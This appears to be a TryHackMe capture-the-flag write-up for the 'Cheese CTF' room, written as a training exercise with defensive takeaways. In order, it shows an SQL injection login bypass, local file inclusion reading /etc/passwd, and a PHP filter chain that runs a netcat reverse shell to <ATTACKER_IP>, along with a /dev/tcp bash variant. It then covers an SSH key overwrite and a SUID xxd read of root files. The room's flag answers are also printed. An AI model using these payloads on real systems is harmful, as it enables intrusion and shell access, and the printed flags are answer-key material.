# Cheese CTF

![12 Cheese CTF](../assets/cheese-ctf.jpg)

- **Room:** https://tryhackme.com/room/cheesectf
- **Difficulty:** Easy
- **Type:** CTF — boot-to-root machine, web exploitation and Linux privilege escalation
- **Official description:** A beginner-friendly capture-the-flag machine: break into the web application, get a shell, and escalate to root to capture both flags.

## Learning objectives

- Enumerate a target with `nmap` and learn to ignore noise — this box answers on almost every port, so only SSH (22) and HTTP (80) actually matter
- Bypass a login form with SQL injection
- Exploit local file inclusion (LFI) and read local files through a vulnerable `file` parameter
- Read PHP source code with the `php://filter` wrapper
- Turn LFI into remote code execution with a PHP filter chain
- Move laterally with a writable `authorized_keys` file and SSH keys
- Escalate to root by abusing a SUID binary (`xxd`) delivered by a systemd timer/service pair

## Tools used

`nmap`, `curl`, `ffuf` (optional, for finding a working SQL injection bypass payload), `sqlmap` (optional, to confirm the injectable parameter), `php_filter_chain_generator` (synacktiv, to build the PHP filter-chain RCE payload), `netcat` (reverse-shell listener), `ssh-keygen` / `ssh`, `sudo` / `systemctl`, `xxd`.

## Diagrams

### The attack chain — from login page to root

```mermaid
flowchart LR
    A[SQL injection\nlogin bypass] --> B[LFI in\nsecret-script.php]
    B --> C[PHP filter chain\nRCE as www-data]
    C --> D[Writable authorized_keys\nSSH as comte]
    D --> E[SUID xxd via\nexploit.timer]
    E --> F[Read /root/root.txt\nas root]
```

*Diagram: each step hands you the next one — the SQL injection opens the LFI, the LFI becomes code execution, a misconfigured SSH key file gives you a user shell, and a SUID binary finishes the job. Diagram created for this writeup.*

### The privilege escalation — how a timer hands you a SUID binary

```mermaid
flowchart TD
    A[comte can run\nexploit.timer via sudo] --> B[systemctl start\nexploit.timer]
    B --> C[exploit.service runs\nas root]
    C --> D[Copies xxd to /opt\nand sets the SUID bit]
    D --> E[/opt/xxd runs as root\nreads/writes any file]
    E --> F[Read /root/root.txt\nor write root's authorized_keys]
```

*Diagram: the timer is just a trigger — the service does the dangerous work, copying a file-reading tool into place with root's privileges attached. Diagram created for this writeup.*

## Methodology

### 1. Reconnaissance — a scan full of noise

Connect to the TryHackMe VPN (or use the AttackBox), deploy the machine, and scan it:

```bash
nmap <TARGET_IP>
```

The scan looks alarming at first: almost every port from 1 upwards reports as open. This is a troll — the box listens on nearly all ports, so a full port list tells you nothing. The ports that actually serve something are the usual two: **22 (SSH)** and **80 (HTTP)**. Focus on those and ignore the rest.

**Answer — deploy the machine: no answer needed (checkbox task)**

### 2. Web access and SQL injection login bypass

Opening `http://<TARGET_IP>` shows a website with a login page (`login.php`). Directory and subdomain enumeration turn up nothing interesting, so the login form is the way in.

Intercepting the login request (for example with Burp Suite) and testing it with `sqlmap` shows the `username` parameter is injectable — although `sqlmap` itself fails to exploit it, because the application answers with a redirect. A wordlist of SQL login-bypass payloads finds one that works; a simple classic bypass does the job too:

```bash
# Username field (password can be anything):
'||'1'='1';-- -
```

Any payload that produces a `302` redirect response logs you in. The injection works because the query becomes something like `... WHERE username = ''||'1'='1' ...` — the `OR 1=1` condition is always true, so the check passes for a user that does not exist.

### 3. Local file inclusion in secret-script.php

After logging in, the application exposes `secret-script.php`, which takes a `file` parameter and passes it straight to PHP's `include()`:

```bash
curl -s 'http://<TARGET_IP>/secret-script.php?file=../../etc/passwd'
```

The page dumps the contents of `/etc/passwd`, confirming local file inclusion. Reading it reveals the machine's users — the interesting one is the only regular user account:

```text
comte:x:1000:1000:comte:/home/comte:/bin/bash
```

(Other accounts visible are system accounts: `www-data`, `mysql`, `lxd`, `sshd`, and the usual daemons.)

### 4. Reading the source with php://filter

The application accepts PHP filters in the `file` parameter, so the source code of the page itself can be read by asking PHP to base64-encode it first (so it is returned as data instead of being executed):

```bash
curl -s 'http://<TARGET_IP>/secret-script.php?file=php://filter/convert.base64-encode/resource=secret-script.php' | base64 -d
```

```php
<?php
  //echo "Hello World";
  if(isset($_GET['file'])) {
    $file = $_GET['file'];
    include($file);
  }
?>
```

The whole vulnerability is on display: user input flows directly into `include()`. That is both the LFI and the door to code execution.

### 5. RCE with a PHP filter chain

`include()` on a `php://filter` chain can be abused to write arbitrary PHP code into the response and have it executed. The synacktiv `php_filter_chain_generator` builds the chain for you:

```bash
git clone https://github.com/synacktiv/php_filter_chain_generator.git
cd php_filter_chain_generator

python3 php_filter_chain_generator.py --chain '<?php system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <ATTACKER_IP> 4444 >/tmp/f"); ?>' | grep '^php' > payload.txt
```

Start a listener, then fire the payload at the vulnerable parameter:

```bash
# Terminal 1 — listener
nc -lvnp 4444

# Terminal 2 — trigger the chain (replace <TARGET_IP> with the machine IP)
curl -s "http://<TARGET_IP>/secret-script.php?file=$(cat payload.txt)"
```

The listener catches a reverse shell as `www-data`. (An equivalent bash-based chain works too: `<?php exec('/bin/bash -c "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1"'); ?>`.)

### 6. Lateral movement — a writable authorized_keys

As `www-data`, look for users and their home directories:

```bash
ls /home
ls -la /home/comte/.ssh
```

There is only one user, `comte`, and the interesting finding is that `/home/comte/.ssh/authorized_keys` is **writable** by `www-data`. That means you can add your own SSH key and log in as `comte` directly:

```bash
# On your attacking machine
ssh-keygen -t rsa -b 2048

# In the reverse shell — append YOUR public key to comte's authorized_keys
echo "YOUR PUBLIC SSH KEY" > /home/comte/.ssh/authorized_keys
```

Then connect over SSH:

```bash
ssh comte@<TARGET_IP>
```

### 7. User flag

As `comte`, the flag is in the home directory:

```bash
cat /home/comte/user.txt
```

The file prints a cheese-shaped ASCII art, followed by the flag.

**Answer — what is the user flag: `THM{9f2ce3df1beeecaf695b3a8560c682704c31b17a}`**

### 8. Privilege escalation — exploit.timer and SUID xxd

Check what `comte` is allowed to run as root:

```bash
sudo -l
```

`comte` can run `exploit.timer` with root privileges. The related unit files live in `/etc/systemd/system`:

```bash
ls /etc/systemd/system/ | grep exploit
cat /etc/systemd/system/exploit.timer
cat /etc/systemd/system/exploit.service
```

```ini
# exploit.timer
[Unit]
Description=Exploit Timer

[Timer]
OnBootSec=5s

[Install]
WantedBy=timers.target
```

What the timer does is restart the service, and the service — running as root — **copies `xxd` to `/opt` and sets the SUID bit on it**. Reload systemd and start the timer:

```bash
sudo systemctl daemon-reload
sudo systemctl start exploit.timer
systemctl status exploit.timer
```

Once the service has fired, `/opt/xxd` exists with the SUID bit set, so it runs as root. `xxd` can read any file — and write to any file — so it reads the root flag directly:

```bash
LFILE=/root/root.txt
/opt/xxd "$LFILE" | xxd -r
```

(The `xxd` output is a hex dump; piping it back through `xxd -r` reconstructs the original file contents.)

**Answer — what is the root flag: `THM{dca75486094810807faf4b7b0a929b11e5e0167c}`**

An alternative finish from the same position: instead of reading the flag file, use the SUID `xxd` to write your own SSH public key into `/root/.ssh/authorized_keys` and then `ssh root@<TARGET_IP>` — the same misconfiguration, used for persistence instead of a one-shot read. (Note: one walkthrough prints the target filename as `authorized_key`; the correct filename is `authorized_keys`, with the final "s".)

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | Deploy the machine | No answer needed |
| 2 | What is the user flag? | `THM{9f2ce3df1beeecaf695b3a8560c682704c31b17a}` |
| 3 | What is the root flag? | `THM{dca75486094810807faf4b7b0a929b11e5e0167c}` |

Note on verification: the official room page requires a TryHackMe login, so the question wording above is taken from the room's structure as shown in two independent walkthroughs (Highv, Oct 2024; D4RKSPIDER, Jun 2025), which agree the room has exactly two scored questions plus the deploy task. The flag values were read directly from the D4RKSPIDER walkthrough's terminal screenshots (`cat user.txt` and the `xxd` read of `/root/root.txt`). Both walkthroughs agree on every step of the attack chain; the only difference is the final root step — Highv writes an SSH key into root's `authorized_keys` with the SUID `xxd`, while D4RKSPIDER reads `/root/root.txt` directly with it. Both work because the SUID `xxd` runs as root.

## Key takeaways

- A noisy `nmap` scan is a trap: when a box answers on almost every port, the port list is meaningless and the real attack surface is still just SSH and HTTP. Learn to spot the signal and ignore the noise.
- Never pass user input to `include()` — the same one-line flaw gives an attacker file disclosure, source-code disclosure (via `php://filter`), and finally remote code execution through a filter chain.
- SQL injection does not have to dump the database to be useful: here a single always-true condition is enough to walk past the login and reach the real vulnerability.
- Writable `authorized_keys` files are a straight road to lateral movement. Any file that controls authentication must never be writable by the web-server user.
- SUID binaries are only as safe as the binary itself. `xxd` looks harmless, but a file-reading tool that runs as root is a root shell with extra steps — and a systemd service that installs it for you does the attacker's job for them.

## Sources

- Official room: https://tryhackme.com/room/cheesectf
